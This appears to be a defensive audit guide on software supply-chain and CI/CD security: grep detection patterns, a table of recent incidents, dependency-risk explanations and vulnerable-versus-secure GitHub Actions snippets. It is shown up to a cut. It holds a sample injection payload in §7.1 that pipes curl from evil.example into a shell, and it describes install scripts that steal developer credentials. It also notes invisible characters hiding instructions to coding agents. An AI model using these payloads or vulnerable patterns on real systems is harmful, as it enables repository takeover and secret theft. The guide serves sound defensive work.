# Supply Chain and CI/CD Security

**Load when:** the repo has dependency manifests or lockfiles (`package.json`, `requirements*.txt`, `pyproject.toml`, `pom.xml`, `build.gradle*`, `go.mod`, `Cargo.toml`, `*.csproj`, `composer.json`, `Gemfile`), anything under `.github/workflows/`, `.gitlab-ci.yml`, `Jenkinsfile`, `azure-pipelines.yml`, `.circleci/`, `bitbucket-pipelines.yml`, `.npmrc`/`.pypirc`/`pip.conf`, release/publish scripts, files that editors or coding agents run by themselves (`.vscode/`, `.devcontainer/`, `.claude/`, `.cursor/`, `.mcp.json`, `.envrc`, `.husky/`), or the user asks about SBOM, SLSA, signing, Dependabot/Renovate, or "is our pipeline safe".

## Grep first (run from the repo root; `.github` is hidden, so `--hidden` is required)
```bash
rg -n --hidden -g '.github/workflows/*' -g '.gitlab-ci.yml' 'pull_request_target|workflow_run|issue_comment|repository_dispatch|allow-unsafe-pr-checkout' .   # §7.2/7.3/7.8
rg -n --hidden -g '.github/workflows/*' -g '.gitlab-ci.yml' '\$\{\{\s*(github\.event\.(issue|pull_request|comment|review|review_comment|pages|commits|head_commit|workflow_run|discussion)\.|github\.head_ref|inputs\.)' .   # §7.1: a finding inside run:/script:, and also inside the prompt or arguments of an AI agent step (§7.10)
rg -n --hidden -g '.github/workflows/*' -g '.gitlab-ci.yml' 'uses: *[^ @]+@(v[0-9][^ ]*|[0-9]+(\.[0-9]+)*|main|master|latest)\s*(#.*)?$' .   # §7.4 not SHA-pinned
rg -n --hidden -g '.github/workflows/*' -g '.gitlab-ci.yml' 'permissions:|write-all|id-token: *write|contents: *write|persist-credentials|self-hosted|actions/cache|cache:' .   # §7.5/7.7/7.8
rg -n --hidden -g '.github/workflows/*' -g '.gitlab-ci.yml' -g 'Dockerfile*' '\bnpm install\b|yarn install\b|curl [^|]*\| *(ba)?sh|AWS_SECRET_ACCESS_KEY|NPM_TOKEN|set -x|printenv' .
rg -n --hidden -g '.npmrc' -g 'pip.conf' -g 'requirements*.txt' -g 'Dockerfile*' -g '*.toml' -g 'nuget.config' -e '--extra-index-url' -e 'registry *=' -e 'ignore-scripts' -e 'packageSourceMapping' -e 'priority *=' .   # §2.2
rg -n -g 'package.json' '"(pre|post)?install" *:|: *"(\*|latest|>=[^"]*)"|"(git\+|git:|github:|https?://|file:)' .   # §2.3, §3
rg -n -g 'package-lock.json' '"resolved":' . | rg -v 'registry\.npmjs\.org'           # §2.4 unexpected sources
rg -n -g 'go.mod' -g 'Cargo.toml' -g 'Gemfile' '^\s*replace |git *=|git:' .           # §3 forks / unpinned git deps
rg -n --hidden -g '.github/dependabot.y*ml' -g 'renovate.json*' -g '.renovaterc*' 'cooldown|minimumReleaseAge|github-actions|docker' .   # §2.3, §7.4
rg -n --hidden -g '.github/**/*.y*ml' -g 'action.y*ml' '\$\{\{\s*(inputs\.|github\.event\.client_payload|github\.ref_name|steps\.[\w-]+\.outputs)' .   # §7.1 incl. composite actions (action.yml): a finding inside run:/script:/prompt: when an outsider can set the value
rg -n --hidden -g '.github/**/*.y*ml' -g 'action.y*ml' 'uses:\s*["\x27]?[^\s"\x27#]+@' . | rg -v '@(sha256:)?[0-9a-f]{40,64}\b'   # §7.4 everything not pinned to a hash: any branch name, and composite actions
rg -n -i --hidden -g '.github/**/*.y*ml' -g 'action.y*ml' -g '.gitlab-ci.yml' -e 'claude-code-(base-)?action|run-gemini-cli|codex-action|actions/ai-inference|copilot' -e '\b(claude|codex|gemini|aider|opencode|cursor-agent)\s+(-p\b|--|exec\b|run\b)' -e 'allowed_non_write_users|allowed_bots|allow-(users|bots)|dangerously-skip-permissions|--yolo|danger-full-access' .   # §7.10 AI agents in CI: who can trigger, which tools, which secrets
rg -n --hidden -g '.github/**/*.y*ml' -g 'action.y*ml' -e 'secrets:\s*inherit|toJSON\(\s*secrets\s*\)' -e 'github\.(actor|triggering_actor)\s*==|author_association' -e '>>\s*"?\$\{?GITHUB_(ENV|PATH|OUTPUT)|(tee\s+-a|Out-File).*GITHUB_(ENV|PATH|OUTPUT)' -e 'upload-artifact|include-hidden-files|^\s*path:\s*["\x27]?(\.|\./|\$\{\{\s*github\.workspace\s*\}\})["\x27]?\s*$' .   # §7.11
rg -n --hidden -g '.github/**/*.y*ml' -g '.gitlab-ci.yml' -e '\b(npm|pnpm|yarn|bun)\s+(stage\s+)?publish\b|twine upload|gh-action-pypi-publish|cargo publish|gem push|nuget push' .   # §2.5: read the whole job: what runs before the publish step?
rg -n --hidden -g '.github/**/*.y*ml' -g '.gitlab-ci.yml' -g 'package.json' -g 'Makefile' -g '*.sh' -e '\b(npx|pnpm dlx|yarn dlx|bunx|uvx|pipx run)\s+[@\w-]' -e '\b(go install|cargo install|pip3? install|gem install|npm (i|install) (-g|--global))\s' .   # §2.8 tools fetched at run time without a lock (npx of a tool in the lockfile is fine)
rg -n --hidden -g '!.git' -e '\b(curl|wget|ADD|Invoke-WebRequest)\b.*https?://\S*(s3[.-]\S*amazonaws\.com|storage\.googleapis\.com|blob\.core\.windows\.net|raw\.githubusercontent\.com|/releases/download/)' .   # §2.8 downloads: who owns that name today, is a checksum verified?
rg -n -g 'yarn.lock' '^\s+resolved "' . | rg -v 'registry\.(yarnpkg\.com|npmjs\.org)'   # §2.4
rg -n --hidden -g '!.git' -g 'composer.json' -g '*.targets' -g '*.props' -g '*.csproj' -e '"allow-plugins"\s*:\s*true|"files"\s*:\s*\[' -e '<Exec\b|UsingTask|CodeTaskFactory|DownloadFile' .   # §2.7 build-time code; own project files match too
{ git ls-files 2>/dev/null || rg --files --hidden -g '!.git' .; } | rg '(^|/)(\.vscode/(tasks|settings|extensions|launch|mcp)\.json|[^/]+\.code-workspace|\.devcontainer/(.*/)?devcontainer\.json|\.devcontainer\.json|\.envrc|\.?mise\.toml|\.gitmodules|\.pre-commit-config\.yaml|\.husky/.+|\.?lefthook\.ya?ml|\.idea/.+|\.(claude|cursor|codex|gemini|amazonq|kiro)/.+|\.mcp\.json|sitecustomize\.py|[^/]+\.pth)$'   # §2.6 files that start programs by themselves: read each one (a .pth may also be a model file)
rg -n --hidden -g '!.git' -g '*.json' -g '*.code-workspace' -g '*.toml' -e '"runOn"\s*:\s*"folderOpen"|allowAutomaticTasks|"(initialize|onCreate|updateContent|postCreate|postStart|postAttach)Command"' -e '"(hooks|SessionStart|PreToolUse|PostToolUse|UserPromptSubmit|apiKeyHelper)"\s*:|enableAllProjectMcpServers|bypassPermissions|autoApprove|alwaysAllow' -e '\w*_BASE_URL"?\s*[:=]|"(PATH|NODE_OPTIONS|BASH_ENV|PYTHONPATH|LD_PRELOAD)"\s*:' .   # §2.6 auto-run commands, auto-approval, redirected API endpoints
rg -n --hidden -g '!.git' '[\x{202A}-\x{202E}\x{2066}-\x{2069}\x{200B}\x{2060}-\x{2064}\x{E0000}-\x{E007F}\x{FE00}-\x{FE0D}\x{E0100}-\x{E01EF}]' .   # §2.6 invisible and direction-changing characters, in code and in text that models read
{ git ls-files 2>/dev/null || rg --files --hidden -g '!.git' .; } | rg '(package-lock\.json|pnpm-lock\.yaml|yarn\.lock|poetry\.lock|uv\.lock|go\.sum|Cargo\.lock|Gemfile\.lock|composer\.lock|packages\.lock\.json)$'   # lockfiles present?
rg -n --hidden -g '.gitlab-ci.yml' -g '*.gitlab-ci.yml' -g 'Jenkinsfile' -g 'azure-pipelines.y*ml' -g '.circleci/*' -g 'bitbucket-pipelines.yml' -g '.buildkite/*' -e '(curl|wget)[^|]*\|\s*(ba|z)?sh' -e '(^\s*-?\s*|[;&|]\s*)(env|printenv|set|export -p|declare -x)\s*(\||;|&|>|$)|set -x|echo .*\$\{?\w*(TOKEN|SECRET|PASS|KEY)' -e 'image:\s*\S+:latest|image:\s*[^:@\s]+$' -e 'key:\s*["\x27]?(shared|global|default)' -e 'CI_MERGE_REQUEST|rules:.*merge_request|when:\s*always|allow_failure:\s*true' .   # non-GitHub CI: remote scripts, secret dumps, mutable images, shared caches
rg -n -g 'Jenkinsfile*' -g '*.groovy' -e 'sh\s*\(?\s*"[^"]*\$\{?(params|env)\.' -e 'sh\s*\(?\s*"""' -e 'withCredentials|credentials\(' -e 'CHANGE_ID|buildingTag|branch\s+.PR-|properties\(\[\s*parameters' .   # Groovy "${params.X}" in sh = injection (use single quotes + env vars); creds reachable from PR builds
rg -n -g 'azure-pipelines*.y*ml' -g '.circleci/*.y*ml' -e '\$\{\{\s*parameters\.|\$\((System\.PullRequest|Build\.SourceBranchName)' -e 'pr:|trigger:|persistCredentials:\s*true' .   # template/parameter injection, PR triggers with secrets
rg -n -g 'Jenkinsfile*' -g '*.groovy' -e '@Library\(\s*["\x27][^@"\x27]+["\x27]\s*\)|@Library\([^)]*@(main|master|develop|HEAD)\b|@Grab\b' -e '\bagent\s+any\b|\bnode\s*(\(\s*\))?\s*\{|\bnode\s*\(\s*["\x27](master|built-in)["\x27]' -e '\b(sh|bat|powershell|pwsh)\b[^\x27\n]*"[^"\n]*\$\{?(CHANGE_(TITLE|BRANCH|AUTHOR\w*)|BRANCH_NAME|TAG_NAME|GIT_BRANCH)\b' .   # §8.2: unpinned shared library, build may land on the controller, PR/branch text interpolated into a shell step
rg -n --hidden -g '.gitlab-ci.yml' -g '*.gitlab-ci.yml' -g '.gitlab/**/*.y*ml' -e '^\s*-?\s*(remote|component):\s*\S+|^\s*ref:\s*["\x27]?(main|master|develop|HEAD)\b' -e '\b(eval|sh -c|bash -c)\b.*\$\{?CI_|CI_COMMIT_(MESSAGE|TITLE|DESCRIPTION)\b|\$\[\[\s*inputs\.' -e 'id_tokens:|CI_JOB_TOKEN|docker:\S*dind|privileged' .   # §8.1: mutable includes (need integrity:/SHA ref), attacker text in scripts, job-token and OIDC use, privileged runners
rg -n --hidden -g 'azure-pipelines*.y*ml' -g '.azure-pipelines/**' -g '.circleci/*.y*ml' -g 'bitbucket-pipelines.yml' -e '\$\((Build\.SourceVersionMessage|Build\.SourceBranch|Build\.RequestedFor)\)|System\.AccessToken|##vso\[task\.setvariable|azureSubscription:|^\s*-\s*group:' -e '<<\s*pipeline\.(parameters\.|git\.(branch|tag))|^\s+[\w-]+:\s*[\w-]+/[\w-]+@(volatile|dev:\S+|\d+(\.\d+)?)\s*$|context:|CIRCLE_OIDC_TOKEN' -e 'pipe:\s*\S+|oidc:\s*true|deployment:\s*\S+|pull-requests:|runs-on:.*self\.hosted' .   # §8.3-8.5: macro/parameter injection, token and service-connection/variable-group use, unpinned orbs and pipes, contexts, where secrets and OIDC are reachable
```

Labels: OWASP Top 10:2025 **A03 Software Supply Chain Failures** (2021: A06); OWASP Top 10 CI/CD Risks **CICD-SEC-1..10**.

**Auditor safety rule:** never run `npm install`, `pip install`, `make`, or a PR's code to "see what happens" during an audit. That is exactly the behaviour the 2025-2026 worms exploited. Use `--ignore-scripts`, read lockfiles statically, and run scanners that parse rather than execute.

## 1. Why this matters now (incident anchors)

| Incident | What happened | Lesson for the audit |
|---|---|---|
| xz-utils, CVE-2024-3094 (Mar 2024) | Maintainer social-engineered over years; backdoor in release tarballs only (not in git), targeting sshd | Release artifacts can differ from source; verify builds, watch maintainer changes |
| tj-actions/changed-files, CVE-2025-30066 (Mar 2025, CISA KEV) | Every version tag repointed to a commit that dumped CI secrets into logs | Tags are mutable; pin full SHAs |
| Shai-Hulud (Sep 2025) / 2.0 (Nov 2025) | First self-replicating npm worm; stole tokens and republished victims' packages; v2 moved to `preinstall`, planted `shai-hulud-workflow.yml`, wiped `$HOME` on failure; 25,000+ repos reported | Install scripts = code execution on every dev box and CI runner |
| 2026 waves (Axios Mar, `@bitwarden/cli` Apr, SAP `@cap-js` Apr, `@antv` May, Red Hat Jun, AsyncAPI Jul) | Maintainer token theft, `preinstall` loaders, orphan commits bypassing review, direct pushes to unprotected release branches | Publish credentials and branch protection are the real perimeter |
| TanStack, 11 May 2026 (CVE-2026-45321) | 84 malicious versions / 42 packages in ~6 min. Chain: `pull_request_target` -> fork writes poisoned pnpm store to Actions cache -> release workflow restores cache -> attacker reads OIDC token from `Runner.Worker` memory -> publishes via trusted publishing | **Malware shipped with valid SLSA Build L3 provenance.** Trusted publisher trusted the whole repo, not one workflow+environment. Postmortem details vary across sources (verify) |

Dates, counts and CVE IDs for the 2025–2026 incidents above come from secondary reporting gathered for this skill; verify against the primary advisory before citing any of them in a report.

## 2. Dependency risks

### 2.1 Typosquatting / slopsquatting
- **Attack:** publish `reqeusts`, `lodahs`, or a name an LLM hallucinates; developer or AI assistant adds it; install script runs.
- **Grep:** new entries in manifest diffs; names 1-2 edits from popular packages; packages < 30 days old, low downloads, single maintainer, recent maintainer change.
- **Fix:** review every new dependency; check against OSV `MAL-` advisories / OpenSSF malicious-packages / Socket-style feeds; registry proxy with allow-list.

### 2.2 Dependency confusion (Birsan 2021)
- **Attack:** internal package `corp-utils` is not on the public registry; attacker publishes `corp-utils@99.0.0` publicly; resolver consulting both picks the higher version.
- **Grep:** `--extra-index-url` in `requirements*.txt`, `pip.conf`, Dockerfiles, CI; unscoped internal npm names; `.npmrc` without `@scope:registry=`; Maven/Gradle with multiple `repositories` and no content filtering; NuGet with multiple sources and no `packageSourceMapping`.

```bash
# VULNERABLE (pip): private names can be satisfied by PyPI
pip install --extra-index-url https://pypi.corp.example/simple corp-utils
# FIXED: one index (a proxy that mirrors PyPI and serves internal names), plus hashes
pip install --index-url https://pypi.corp.example/simple --require-hashes -r requirements.txt
```
```ini
# FIXED (.npmrc): internal scope bound to private registry
@corp:registry=https://npm.corp.example/
ignore-scripts=true
```
Also reserve internal names/scopes on public registries. Other ecosystems: uv `[[tool.uv.index]]` with `explicit = true` plus `[tool.uv.sources]` mapping internal packages to it; Poetry source `priority = "explicit"`; NuGet `packageSourceMapping`; Gradle `exclusiveContent { forRepository {...}; filter { includeGroup("com.corp") } }`; Go `GOPRIVATE`/`GONOSUMDB` limited to your module prefix. Exploit check: for each internal package name, is it (or its scope) unclaimed on the public registry? If yes and any resolver can fall back to public, it is exploitable today.

### 2.3 Malicious install scripts
- **Attack:** `"preinstall": "node setup.mjs"` runs on `npm install` with the developer's or runner's env: harvests `~/.npmrc`, `~/.aws`, `.env`, `GITHUB_TOKEN`, then self-publishes.
- **IoCs:** new `preinstall`/`install`/`postinstall` in a dependency; bundled Bun/Node runtime downloads; `optionalDependencies` pointing at git URLs; obfuscated `setup.mjs`/`bundle.js`; new unknown workflow files in repos.
- **Payload at import time:** blocking install scripts does not stop code that runs when the package is imported. Jobs that build or test with dependencies must hold no secrets.
- **Fix:** `ignore-scripts=true` in `.npmrc` (and `npm ci --ignore-scripts` in CI), allow-list the few packages that need build steps: pnpm `onlyBuiltDependencies` (pnpm 10 skips dependency build scripts unless allow-listed; verify for the installed version), Yarn Berry `enableScripts: false` + `dependenciesMeta.<pkg>.built: true`, Bun `trustedDependencies`, `@lavamoat/allow-scripts` for npm. npm 12 (released 8 Jul 2026) does not run dependency `preinstall`/`install`/`postinstall` scripts or the implicit node-gyp build unless the root `package.json` lists the package under `allowScripts` (written by `npm install-scripts approve`), and refuses git and remote-URL dependencies (`allow-git` and `allow-remote` default to `none`). A skipped script is only a warning: set `strict-allow-scripts=true` in CI. Findings: `dangerously-allow-all-scripts`, `allow-git=all`, a blanket approval list. Older npm has none of these defaults, so check which npm version CI, the Node image and `engines` really use.
- **Cooldowns** cut exposure to zero-day malicious versions (most are pulled within hours/days). Syntax below is from memory: **verify** against current docs.
```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule: { interval: weekly }
    cooldown: { default-days: 3 }     # optional: semver-major-days / semver-minor-days / semver-patch-days
```
  Renovate: `"minimumReleaseAge": "3 days"` (with `"internalChecksFilter": "strict"` so young releases are held, not just flagged). Package-manager-side gates also exist (pnpm `minimumReleaseAge`, Yarn `npmMinimalAgeGate`; verify names and versions; npm `min-release-age`, in days, off by default). Security fixes may need to bypass the cooldown deliberately.

### 2.4 Lockfile tampering
- **Attack:** a PR changes `package-lock.json`/`yarn.lock` so `resolved` points at an attacker tarball (or a git URL) while `package.json` looks untouched; reviewers skip lockfile diffs.
- **Fix:** lint lockfiles in CI and require CODEOWNERS review on lockfile changes (during an audit, recommend this for CI; ask before installing/running the tool yourself):
```bash
npx lockfile-lint@<pinned-version> --path package-lock.json --type npm \
  --allowed-hosts npm --validate-https --validate-integrity --validate-package-names   # flags: verify for your version
```
  For pip, `--require-hashes`; for Go, `go mod verify`; for others, frozen installs (section 3) fail when the lockfile and manifest disagree.
- **New packages in the diff:** look at entries that are *new*, not only at changed URLs. After a maintainer takeover the visible source stays the same and a patch release gains one unfamiliar transitive package that the parent never imports. Check its age, publisher and whether anything uses it.
- **Same version, new commit:** in `composer.lock` a changed `source.reference` or `dist.reference` with an unchanged `version` means the tag was moved. Treat it as compromise until explained. For Go, read the code the module proxy serves (`go mod download -json`), not the repo page: a cached version can differ from the current tag.

### 2.5 Account/token takeover
The dominant 2025-2026 vector. Audit the *publisher* side too: is `NPM_TOKEN`/`PYPI_TOKEN` a long-lived secret in CI? Is trusted publishing scoped to a single workflow file + protected environment? Is 2FA enforced for maintainers?
- **Isolate the publish identity.** Any code in a job with `id-token: write` or a publish token can ask for the token and publish by itself, skipping the publish step (TanStack). So that job must not install dependencies, build, test or restore a cache. Build in one job with `contents: read`, hand the package over as an artifact, publish in a second job that only downloads and publishes.
- **Registry side (ask):** npm "Require two-factor authentication and disallow tokens" is on (without it a stolen old token still publishes after trusted publishing is set up); the trusted publisher names an environment (optional on npm, so often missing) that is limited to protected branches or tags; widely used packages allow only `npm stage publish`, which a person approves with 2FA. With `workflow_call`, npm checks the *calling* workflow's name.

### 2.6 Files that run when a developer opens or enters the repo (CWE-829, CWE-1007)
- **Attack:** a pull request, a worm or a "please review my project" repo adds a file that an editor, coding agent, dev container, shell or git runs by itself; the developer opens the folder and the command runs with their keys. Once a folder is trusted, a later pull can add commands.

| File | What runs or changes | Look for |
|---|---|---|
| `.vscode/tasks.json`, `*.code-workspace` | Tasks with `runOn: folderOpen` start when a trusted folder is opened | the command, and `task.allowAutomaticTasks` set to on |
| `.vscode/extensions.json`, `.vscode/settings.json` | Recommended extensions are code with the user's rights; settings can point tools at a program in the repo | unknown publishers; interpreter, linter or `git.path` values inside the workspace |
| `.claude/`, `.cursor/`, `.codex/`, `.gemini/`, `.amazonq/`, `.kiro/`, `.mcp.json` | Hooks and project MCP servers start programs; a base-URL setting sends the API key and prompts to another host; allow-lists switch approvals off | hook commands, MCP `command`, `*_BASE_URL`, `apiKeyHelper`, auto-approve entries |
| `devcontainer.json` | Lifecycle commands run on create and start; **`initializeCommand` runs on the host**, not in the container | downloads, host mounts, `privileged`, Docker socket |
| `.envrc`, `mise.toml`, `Makefile`, `sitecustomize.py`, `*.pth` | Shell or interpreter start-up code; a project-set `PATH` lets a repo file replace `git` or `node`, `BASH_ENV` and `NODE_OPTIONS` load code | environment changes, `source_url`, relative `PATH` entries |
| `.husky/`, `lefthook.yml`, `.pre-commit-config.yaml`, `prepare` script | Git hooks installed for every developer | unpinned hook repos, commands that download |
| `.gitmodules` | A submodule brings foreign code; old git could be made to run a hook during a recursive clone (CVE-2025-48384) | owners you do not control; git older than 2.43.7, 2.44.4, 2.45.4, 2.46.4, 2.47.3, 2.48.2, 2.49.1 or 2.50.1 on its release line |
| Any text file | Direction-control characters make code read differently from how it runs; variation selectors, zero-width and tag characters hide a payload or an instruction to a coding agent | any hit in code, rules, skills or prompts; long runs; hits next to `eval`, `Buffer.from`, `codePointAt`. Normal in translations and right-to-left text; flag emoji use tag characters |

- **Read each hit:** what runs, does it download or decode, is the script it calls in the repo, who added it and when. `.git/config` settings such as `core.fsmonitor` and `core.hooksPath` also run commands; a normal clone does not bring them, a zip or copied folder with `.git` inside does.
- **Finding when:** the command fetches remote code, is obfuscated, was added outside review (treat as possible compromise: fix-playbooks-platform.md §9), or runs on open without need. A changed API endpoint or a shared auto-approve setting is a finding on its own.
- **Fix:** remove `folderOpen`; make setup one documented command that calls a reviewed script in the repo and pins what it fetches; no endpoint overrides or auto-approval in shared settings; put all these paths under CODEOWNERS like workflows; fail CI on the invisible-character search. Open unknown repos untrusted or in a throw-away container without credentials.
- **Test:** a CI check that fails on `folderOpen`, on `*_BASE_URL` in shared agent settings and on a file with U+202E in it, and passes on the clean tree.

### 2.7 Code that runs at build time, by ecosystem (CWE-829)
npm is not the only place where a dependency runs code before your app starts.

| Ecosystem | What runs | Look for | Fix |
|---|---|---|---|
| Python | sdist build (`setup.py`, build backend); `import` lines in `.pth` files at every interpreter start, even from a wheel | sdist-only dependencies; `.pth` or `sitecustomize.py` in the repo or in vendored wheels | `--require-hashes --only-binary :all:` with named exceptions |
| Rust | `build.rs` and proc macros at compile time | new `[build-dependencies]`; a `build.rs` that uses the network, `Command`, `env::vars` or home paths | `--locked`; cargo-deny or cargo-vet; read `build.rs` of new crates |
| .NET | a package's `build/*.targets` and `*.props` are imported by MSBuild | `<Exec`, `UsingTask`, `CodeTaskFactory`, `DownloadFile` | locked restore, source mapping, `ExcludeAssets="build"` where the package still works |
| Ruby | `extconf.rb` at gem install; the gemspec of a git gem | new gems with native extensions | frozen bundle; read the extension script |
| PHP | Composer plugins and root scripts; `autoload.files` on every request | `"allow-plugins": true`; new `files` entries in a dependency | name each allowed plugin (default is none); `--no-plugins --no-scripts` in CI |

**Fix for all:** build and test in a job with no secrets, no publish identity and restricted egress.

### 2.8 Downloads, dead names, and what you publish
- **Dead names:** install scripts and docs keep pointing at a deleted bucket, an expired domain or a renamed account; whoever registers the name again serves the file. For each download: who owns the name today, and is a SHA-256 stored in the repo checked before use? Fix: remove dead URLs, verify the checksum, keep every name you have shipped.
- **Tools fetched at run time:** `npx pkg@latest`, `go install x@latest` or a bare `pip install tool` in CI runs whatever is newest today. Make it a locked dev dependency or pin an exact version.
- **Unintended files in a package (CWE-538):** npm publishes everything that is not ignored when `package.json` has no `files` list, so source maps, tests, internal docs and `.env` can ship. Fix: a `files` list (Cargo and Python builds: `include`/`exclude`) and a CI check that fails when `npm pack --dry-run --ignore-scripts` lists `*.map`, `.env*` or anything unexpected. A published version stays copied: rotate any secret found in one.

## 3. Manifest and lockfile checklist by ecosystem

| Ecosystem | Lockfile must exist | Frozen install in CI | Red flags |
|---|---|---|---|
| npm | `package-lock.json` | `npm ci` | `npm install` in CI; `"*"`/`latest`/`>=` ranges; `resolved` not on expected registry; `git+`, `http:`, tarball URLs; missing `integrity: sha512-` |
| pnpm | `pnpm-lock.yaml` | `pnpm install --frozen-lockfile` | unrestricted build scripts; store cached across trust boundaries (TanStack) |
| yarn | `yarn.lock` | `yarn install --immutable` (Berry) / `--frozen-lockfile` (v1) | `enableScripts` true for all |
| pip | `requirements.txt` with hashes | `pip install --require-hashes` | `--extra-index-url`; unpinned `pkg>=1.0`; `git+https` without commit |
| Poetry / uv | `poetry.lock` / `uv.lock` | `poetry install --sync` (verify flag for your version) / `uv sync --locked` | secondary sources with `priority` allowing fallback for private names |
| Maven | (no native lock) | enforce versions, checksum policy `fail` | `LATEST`/`RELEASE`/version ranges `[1.0,)`; `http://` repos; SNAPSHOT in release |
| Gradle | `gradle.lockfile` + `verification-metadata.xml` | `--dependency-verification strict` (verify) | `+` dynamic versions; `mavenLocal()`; wrapper jar not validated (`gradle/actions/wrapper-validation`); no `distributionSha256Sum` in `gradle-wrapper.properties` |
| Go | `go.sum` | `go mod verify`; `GOFLAGS=-mod=readonly` | `GONOSUMDB`/`GONOSUMCHECK`/`GOFLAGS=-insecure`; `replace` to forks/local paths; `GOPRIVATE` too broad |
| Cargo | `Cargo.lock` (commit it for binaries) | `cargo build --locked` | `git =` deps without `rev`; `build.rs` in new deps; run `cargo audit`/`cargo deny` |
| NuGet | `packages.lock.json` | `dotnet restore --locked-mode` | multiple feeds without `packageSourceMapping`; floating `*` versions |
| Composer | `composer.lock` | `composer install` (not `update`) | `minimum-stability: dev`; VCS repos; `scripts` running on install |
| Bundler | `Gemfile.lock` | `bundle config set frozen true` | multiple `source` blocks without `source ... do` scoping; `git:` without `ref:` |

## 4. SCA, malicious-package checks and verification commands

```bash
npm audit --omit=dev --audit-level=high
npm audit signatures                      # registry signatures + provenance attestations
pip-audit -r requirements.txt --require-hashes
osv-scanner scan source -r .              # lockfiles across ecosystems; OSV incl. MAL- IDs (v2 syntax: verify)
trivy fs --scanners vuln,secret,misconfig .
syft dir:. -o cyclonedx-json > sbom.cdx.json && grype sbom:sbom.cdx.json --fail-on high
cargo audit ; govulncheck ./...            # Rust; Go (reachability-aware)
```
Caveat: CVE-based SCA catches *known vulnerable* versions, not a malicious version published an hour ago. Pair with malicious-package feeds, cooldowns, script blocking, and CI egress restrictions.
Manifest confusion: the registry's metadata for a package can differ from the `package.json` inside its tarball, so a tool that reads only the registry can miss scripts and dependencies. Use a scanner that opens the tarball. A source review can hardly see this.

## 5. SBOM, SLSA, Sigstore, Scorecard

- **SBOM:** CycloneDX (OWASP, ECMA-424) or SPDX (ISO/IEC 5962; SPDX 3.0). Generate per release with Syft, Trivy (`trivy fs --format cyclonedx`), or `cdxgen`; attach to the release; scan it with Grype/OSV-Scanner. An SBOM is inventory, not protection.
- **SLSA v1.2 Build track:** L0 none; **L1** provenance exists (platform-generated); **L2** hosted platform signs provenance, consumers verify (stops post-build tampering); **L3** hardened builds: runs cannot influence each other, signing secrets inaccessible to user steps (stops in-build tampering). v1.2 also reintroduces a Source track (levels: verify).
- **Why provenance did not stop TanStack:** provenance truthfully said "built by workflow X in repo Y". The build was influenced by a fork PR through a shared cache, and the publisher trusted any workflow in the repo. **Provenance attests where, not that the build was benign.** Audit: which workflow/environment does the registry trust? Does the release job restore caches written by untrusted triggers? Is the release job gated by an environment with required reviewers?
- **Sigstore/cosign** (keyless, Fulcio certs + Rekor log). Always pin identity *and* issuer:
```bash
cosign verify ghcr.io/org/app@sha256:<digest> \
  --certificate-identity 'https://github.com/org/app/.github/workflows/release.yml@refs/heads/main' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
gh attestation verify oci://ghcr.io/org/app@sha256:<digest> --repo org/app
slsa-verifier verify-artifact app.tgz --provenance-path app.intoto.jsonl --source-uri github.com/org/app
```
  Vulnerable: `cosign verify --certificate-identity-regexp '.*'` (accepts anyone's signature).
- **OpenSSF Scorecard** (`scorecard --repo=github.com/org/app`): Critical = Dangerous-Workflow, Webhooks; High = Token-Permissions, Branch-Protection, Code-Review, Signed-Releases, Binary-Artifacts, Dependency-Update-Tool, Maintained, Vulnerabilities; Medium = Pinned-Dependencies, SAST, SBOM, Packaging, Fuzzing, Security-Policy. Cite these names in findings.
- **Immutable releases** (GitHub; a repo or org setting, so ask): once on, the assets and the tag of a new release cannot be changed. Turn it on if the repo publishes releases, and prefer dependencies that use it.

## 6. OWASP Top 10 CI/CD Security Risks (mapping is auditor inference)

| ID | Risk | Typical finding |
|---|---|---|
| CICD-SEC-1 | Insufficient Flow Control | unprotected release branch (AsyncAPI), orphan commits bypassing review (Red Hat), no required reviewers on deploy env |
| CICD-SEC-2 | Inadequate IAM | stale maintainers, shared bot accounts, OIDC `sub` wildcard |
| CICD-SEC-3 | Dependency Chain Abuse | confusion, typosquats, install scripts, unpinned actions |
| CICD-SEC-4 | Poisoned Pipeline Execution | pwn requests, script injection, artifact/cache poisoning |
| CICD-SEC-5 | Insufficient PBAC | default write `GITHUB_TOKEN`, `id-token: write` workflow-wide |
| CICD-SEC-6 | Credential Hygiene | static cloud keys, `NPM_TOKEN`, secrets echoed to logs, JSON blob secrets |
| CICD-SEC-7 | Insecure System Config | non-ephemeral self-hosted runners, public repo self-hosted runners |
| CICD-SEC-8 | Ungoverned 3rd-party Services | mutable `uses:`, over-scoped GitHub Apps/webhooks |
| CICD-SEC-9 | Artifact Integrity | no provenance verification at deploy, unsigned images |
| CICD-SEC-10 | Logging & Visibility | no audit-log streaming, no alert on new workflow files/secret changes |

## 7. GitHub Actions: vulnerable vs secure

### 7.1 Script injection (CICD-SEC-4)
- **Attack:** PR title `"; curl -sSfL https://evil.example/x | sh; #` is spliced into the shell before it runs. With write token or secrets in scope, that is repo takeover.
- **Grep:** `\$\{\{\s*(github\.event\.(issue|pull_request|comment|review|review_comment|pages|commits|head_commit|workflow_run)\.|github\.head_ref|inputs\.)` inside `run:` or `actions/github-script` `script:`. Attacker-controlled fields: titles, bodies, `head_ref`, `head.label`, commit messages, author name/email, page names.
- **Composite actions:** the `run:` steps of an `action.yml` receive `${{ inputs.* }}` from their callers, so trace each caller. `client_payload`, `ref_name` and step outputs count when an outsider can set them.
```yaml
# VULNERABLE
- run: |
    echo "Thanks for PR: ${{ github.event.pull_request.title }}"
# SECURE: expression goes to env (data), shell reads a quoted variable
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    echo "Thanks for PR: $PR_TITLE"
```

### 7.2 `pull_request_target` pwn request (CICD-SEC-4)
- **Attack:** the trigger runs in base-repo context (secrets, write token, cache write). Checking out and running fork code (`npm install` executes the attacker's `package.json` scripts) hands them all of it.
- **Grep:** `pull_request_target` together with `ref: ${{ github.event.pull_request.head.(sha|ref) }}`, `refs/pull/`, `gh pr checkout`, `git clone`/`git fetch` of the fork, `allow-unsafe-pr-checkout`, third-party checkout actions.
```yaml
# VULNERABLE
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: "${{ github.event.pull_request.head.sha }}" }
      - run: npm install && npm test
# SECURE: untrusted build in unprivileged pull_request
on: pull_request
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<40-char-sha>  # vX.Y.Z, >= patched release (see 7.9)
        with: { persist-credentials: false }
